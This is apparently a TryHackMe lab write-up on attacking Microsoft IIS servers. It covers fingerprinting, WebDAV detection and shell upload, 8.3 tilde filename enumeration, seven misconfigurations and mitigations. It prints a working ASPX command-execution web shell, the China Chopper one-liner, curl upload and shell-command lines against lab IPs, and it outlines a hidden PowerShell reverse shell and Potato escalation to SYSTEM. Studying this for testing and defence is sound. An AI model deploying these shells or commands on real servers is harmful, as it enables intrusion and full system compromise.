# IIS Attacks — Fingerprinting, WebDAV Shell Upload, Tilde Enumeration & Misconfigurations

**Category:** Web Application Security — Microsoft IIS Attack Surface
**Platform:** TryHackMe

## Overview

This write-up is a comprehensive reference for attacking Microsoft IIS web servers: architecture-aware fingerprinting, detecting and exploiting WebDAV for web shell upload, the 8.3 short-filename ("tilde") enumeration side-channel, full ASPX web shell usage through privilege escalation, and seven distinct IIS misconfigurations that create exploitable conditions without requiring any CVE at all.

## 1. IIS Fingerprinting & Enumeration

**HTTP banner grabbing:**
```bash
curl -I http://10.129.190.240
```

### IIS Architecture — The Parts That Matter for Attacks

- **HTTP.sys** is a kernel-mode driver that receives all HTTP traffic *before* any IIS process touches it. A vulnerability here (e.g. **CVE-2022-21907**) runs in kernel context — a crash at that level is a **Blue Screen of Death**, not a graceful web server error.
- **Isolation:** each IIS Application Pool runs in its own `w3wp.exe` process with a unique identity.
- **Default Identity:** most pools use `ApplicationPoolIdentity`, a virtual account (`IIS APPPOOL\<pool name>`).
- **Security Risk:** both `ApplicationPoolIdentity` and `NETWORK SERVICE` hold **`SeImpersonatePrivilege`** by default — enabling "Potato-style" privilege escalation from a low-level web shell account straight to SYSTEM (see Section 4).

## 2. WebDAV Detection & Exploitation

### Detection — the `OPTIONS` Method

```bash
curl -X OPTIONS http://10.129.190.240 -sv 2>&1 | grep -E "Allow:|DAV:"
```
- **Disabled:** `Allow` header shows only standard methods (`GET`, `POST`, etc.).
- **Enabled:** presence of `PUT`, `MOVE`, `DELETE`, and a `DAV:` header confirms WebDAV is active.

**The vulnerability:** if a directory allows `PUT` (upload) *and* has script execution enabled, an attacker can upload a web shell (`.aspx`/`.php`) and execute it for full RCE.

### Testing Which File Types Can Be Uploaded AND Executed

```bash
curl -s -o /dev/null -w "PUT aspx: %{http_code}\n" -X PUT \
  --data '<%@ Page Language=Jscript%><%Response.Write(1+1)%>' \
  http://10.129.190.240/webdav/test.aspx
```

- **Upload success:** `201 Created` confirms write access. `401`/`403` indicates the directory is protected.
- **Verify execution** by requesting the uploaded file (`GET`):
  - **Executing:** the response shows the *computed result* (`2`, not `1+1`) — the server executes the script.
  - **Static serving:** the response shows *raw source code* — the server treats it as a static file; no RCE here.

### Normal vs. Suspicious Traffic Patterns

| Signal | Normal | Suspicious |
|---|---|---|
| HTTP methods | `GET, POST, HEAD` | `OPTIONS` returning `DAV:` header; `PUT`, `MOVE`, `PROPFIND` |
| URI paths | `.htm`, `.aspx`, `.js`, `.css`, static assets | Paths containing `~`; newly-appeared `.aspx` files in writable directories |
| Status codes | `200, 304, 301, 302, 404` | `201 Created` (file uploaded via PUT); unexpected `PUT`/`DELETE` in logs |
| Server header | Present, matches expected version | Suppressed, or reveals an EOL version like `IIS/6.0` |

## 3. IIS Tilde (8.3 Short Filename) Enumeration

**The problem:** IIS's legacy 8.3 short-filename support creates a side-channel information leak — attackers can brute-force the `~1` suffix pattern to discover hidden files/directories **without knowing the full name**, and this technique can also **bypass WAFs** that only inspect long filenames.

**How it works:** sending a probe like `GET /ABCD~1.XXX HTTP/1.1`:
- **If it exists:** IIS maps the short name to the real object, returning a distinguishable response (e.g. `404` if access is denied, `403` if the file exists but isn't public).
- **If it doesn't exist:** a standard `404`, often with a different byte size/content length.

By measuring these tiny timing/content-length differences, an automated tool brute-forces the short name character by character.

### Scanning with `iis_shortname_scan.py`

Acts as an "Oracle" for the server:
- **Recursive brute-forcing:** probes character by character (`A~1.*`, `B~1.*`, `BA~1.*`), analyzing response differences to confirm existence.
- **Wildcard usage:** the `*` wildcard identifies the prefix without knowing the extension, narrowing the search space.
- **Reconstruction:** matched entries are marked `[Done]` and categorized as `Dir:` or `File:`.

**In short:** it turns a blind guess into systematic, letter-by-letter discovery of hidden files and directories.

### What a Short Name Reveals

| Short Name Discovered | Likely Full Name | Why It Matters |
|---|---|---|
| `BACKUP~1/` | `BackupFiles/`, `Backup_2024/` | Backup data — likely sensitive |
| `ADMINI~1/` | `AdminInterface/`, `Administration/` | Admin panel — restricted access |
| `CONFIG~1.ASP` | `configuration.asp`, `config_old.asp` | May contain credentials |
| `USERS_~1.XLS` | `users_backup.xlsx` | User data export — high-value target |

**Full workflow:** discover a hidden short name → resolve the likely full name → access it directly (if directory listing is enabled) → retrieve sensitive files/credentials. The scanner effectively maps an otherwise-invisible file structure.

## 4. WebDAV Exploitation — Shell Upload to Reverse Shell to SYSTEM

### Three Conditions for a Successful Shell Upload
1. **WebDAV enabled** on the target directory.
2. **Valid credentials** with write permission on the WebDAV directory.
3. **Script Execute permission** set — IIS passes `.aspx` requests to the ASP.NET handler rather than serving them statically.

### Preparing the ASPX Shell (`cmd.aspx`)
```aspx
<%@ Page Language="C#" %>
<%
  string cmd = Request.QueryString["cmd"];
  if (!string.IsNullOrEmpty(cmd)) {
      var proc = new System.Diagnostics.Process();
      proc.StartInfo.FileName = "cmd.exe";
      proc.StartInfo.Arguments = "/c " + cmd;
      proc.StartInfo.UseShellExecute = false;
      proc.StartInfo.RedirectStandardOutput = true;
      proc.Start();
      Response.Write("<pre>" + proc.StandardOutput.ReadToEnd() + "</pre>");
  }
%>
```

### Uploading via NTLM-Authenticated PUT
IIS often protects `/webdav/` with Windows Authentication — anonymous users can `GET` but not `PUT`/`DELETE`/`MOVE`. **NTLM** proves identity without transmitting the plaintext password over the wire; curl's `--ntlm` flag performs this handshake:
```bash
curl -v --ntlm -u 'webdav_user:P@ssw0rd!123' -T cmd.aspx http://10.130.138.226/webdav/cmd.aspx
```

**Confirm execution:**
```bash
curl "http://10.130.138.226/webdav/cmd.aspx?cmd=whoami"
```

### Step 1 — Execute Commands Through the Shell
```bash
curl "http://10.130.160.134/webdav/cmd.aspx?cmd=hostname"
curl "http://10.130.160.134/webdav/cmd.aspx?cmd=ipconfig"
curl "http://10.130.160.134/webdav/cmd.aspx?cmd=dir+C:\\"
```
Because the shell executes within the IIS worker process (`w3wp.exe`), it inherits the configured **Application Pool Identity**'s permissions.

### Step 2 — Escalate to a Reverse Shell
1. **Start a listener** on the attack box: `nc -lvnp 443`
2. **Trigger a reverse shell** via the web shell using an encoded PowerShell one-liner (`-Exec Bypass` to avoid execution-policy blocks, `-W Hidden` to run silently).
3. **Verify access:** `whoami /priv`

### Step 3 — Privilege Escalation via Token Impersonation
If `SeImpersonatePrivilege` is enabled (the IIS default), tools like **PrintSpoofer** or **GodPotato** escalate to SYSTEM via token impersonation:

**How "Potato" tools work:**
1. **The Trigger:** the tool creates a Named Pipe it controls.
2. **The Bait:** it tricks/forces a high-privilege service (running as SYSTEM) to authenticate against that pipe.
3. **The Theft:** because the exploit process holds `SeImpersonatePrivilege`, it captures the SYSTEM token during that authentication.
4. **The Elevation:** the stolen SYSTEM token spawns a new process (`cmd.exe`/`powershell.exe`) running with full administrative rights.

### China Chopper — What Real-World ASPX Shells Look Like
A legendary, 73-byte web shell used by threat actors (e.g. **HAFNIUM**) since 2012:
```aspx
<%@ Page Language="Jscript"%><%eval(Request.Item["chopper"],"unsafe");%>
```
- **Minimalist:** a single line using `eval()` to execute arbitrary commands.
- **Encoded payloads:** commands sent via HTTP POST as encoded parameters, evading basic traffic inspection.
- **Defender's strategy:** signature-hunt for `eval(`/`execute(` patterns in `.aspx` files; monitor web directories for unexpected, small files outside the application's baseline.

## 5. IIS Misconfigurations (No CVE Required)

### Misconfiguration 1 — Directory Listing Enabled
Displays a full file index instead of an error page when no default document exists, exposing backups (`.bak`, `.zip`, `.sql`), configs (`.config`, `.log`), and source code.
```bash
curl http://10.128.173.46/uploads/
```

### Misconfiguration 2 — HTTP PUT/DELETE Without Authentication
WebDAV (or similar) allows `PUT`/`DELETE` with no authentication — enabling both arbitrary file upload (shell RCE) and unauthorized deletion (DoS). Sometimes accidentally enabled **globally**, not just on `/webdav/`.
```bash
curl -X OPTIONS http://10.128.173.46/ -sv 2>&1 | grep "Allow:"
```

### Misconfiguration 3 — `web.config` Exposure
The master ASP.NET config file contains DB connection strings, API keys, SMTP credentials, and encryption keys. Normally blocked (404) by IIS by default, but misconfigured request filtering can expose it:
```bash
curl http://TARGET_IP/web.config
```
A `200 OK` with `<configuration>` XML content is "keys to the kingdom" — instant credential harvest.

### Misconfiguration 4 — Verbose Error Messages
Unhandled runtime errors can leak system paths, source code logic, stack traces, and DB query syntax. Controlled by `customErrors` in `web.config`:
- `mode="Off"` — full stack traces to everyone (**dangerous**)
- `mode="RemoteOnly"` — hidden from external visitors, shown to localhost
- `mode="On"` — generic safe error page to all users (**secure**)

### Misconfiguration 5 — `trace.axd` Left Enabled
A built-in ASP.NET diagnostic tool logging HTTP headers, form inputs, session cookies, and auth tokens — replayable by an attacker to hijack sessions. **Fix:** `<trace enabled="false" />` in `web.config`.

### Misconfiguration 6 — TRACE Method Enabled
Echoes the received request back to the client — exploitable for **Cross-Site Tracing (XST)** to steal headers (auth tokens, cookies) normally inaccessible to client-side scripts.
```bash
curl -X TRACE http://TARGET_IP/ -sv
```
A `200 OK` with the request body echoed back confirms it's enabled.

### Misconfiguration 7 — Application Pool Running as a Privileged Account
If the AppPool runs as SYSTEM/Administrator instead of the restricted `ApplicationPoolIdentity`, any code execution (via a web shell) automatically inherits full elevated privileges — no further privilege escalation exploit needed.
```bash
whoami    # via the web shell
```
`nt authority\system` confirms the server is effectively fully compromised the moment a shell lands.

## 6. Automation — NSE Scripts for IIS

| Script | What It Does |
|---|---|
| `http-methods` | Sends an `OPTIONS` request and parses the `Allow:` header for permitted methods |
| `http-webdav-scan` | Probes for WebDAV support and retrieves the server's DAV headers |
| `http-iis-webdav-vuln` | Tests for IIS WebDAV authentication bypass (CVE-2009-1535, IIS 5/6) |
| `http-ntlm-info` | Sends an NTLM auth request and extracts target info from the NTLM challenge response |

```bash
nmap -sV -p 80 10.128.173.46
nmap --script http-methods -p 80 10.128.173.46
nmap --script http-webdav-scan -p 80 10.128.173.46
nmap --script http-ntlm-info --script-args http-ntlm-info.root=/webdav/ -p 80 10.128.173.46
```

## Key Takeaways

- **IIS fingerprinting establishes the version and feature surface before any active exploitation** — the version determines which CVEs apply, and enabled features like WebDAV reveal direct attack paths independent of any CVE.
- **8.3 tilde enumeration reveals what wordlist brute-forcing misses** — the short-name format is predictable even when the full filename is entirely unguessable.
- **WebDAV shell upload requires three conditions simultaneously** (enabled, writable, script-execute permission on the same directory) — the PUT→execute bypass works because IIS applies handler mappings **at request time**, not at upload time.
- **ASPX web shells inherit `SeImpersonatePrivilege` by default via the Application Pool identity**, making Potato-style SYSTEM escalation the natural, near-automatic next step after any successful shell upload on IIS.
- **Every misconfiguration in Section 5 is independently exploitable with zero CVE** — this is the single biggest practical takeaway: a fully patched IIS server can still be completely compromised through configuration alone.

## Mitigation

- Disable directory browsing/listing in production; ensure a default document exists in every served directory.
- Disable WebDAV entirely where not explicitly required; if required, enforce authentication and disable script execution on the WebDAV directory specifically.
- Explicitly deny requests for `web.config` (and verify this isn't broken by custom handler mappings) via IIS request filtering.
- Set `customErrors mode="On"` in all production `web.config` files.
- Disable `trace.axd` (`<trace enabled="false" />`) and the HTTP `TRACE` method via IIS Request Filtering/URLScan.
- Run Application Pools under `ApplicationPoolIdentity` or a dedicated least-privilege service account — never SYSTEM/Administrator.
- Apply File System ACLs scoped to the minimum access each AppPool identity actually requires.
- Patch HTTP.sys and IIS core components promptly given the kernel-level blast radius of vulnerabilities there.
- Monitor for the suspicious traffic patterns in the table above (unexpected `201 Created`, `DAV:` headers, tilde-pattern requests) as detection signals.

## Tools Used

- `curl` (`-I`, `-X OPTIONS`, `-X PUT`, `-X TRACE`, `--ntlm`) — fingerprinting, WebDAV detection, shell upload, misconfiguration checks
- `iis_shortname_scan.py` — automated 8.3 short-filename enumeration
- `nmap` with NSE scripts (`http-methods`, `http-webdav-scan`, `http-iis-webdav-vuln`, `http-ntlm-info`) — automated IIS attack-surface scanning
- **PrintSpoofer / GodPotato** — `SeImpersonatePrivilege` token-impersonation privilege escalation
- `nc` (Netcat) — reverse shell catcher

---
*Write-up by Fathy Nasef — Red Team / Penetration Testing practice notes.*
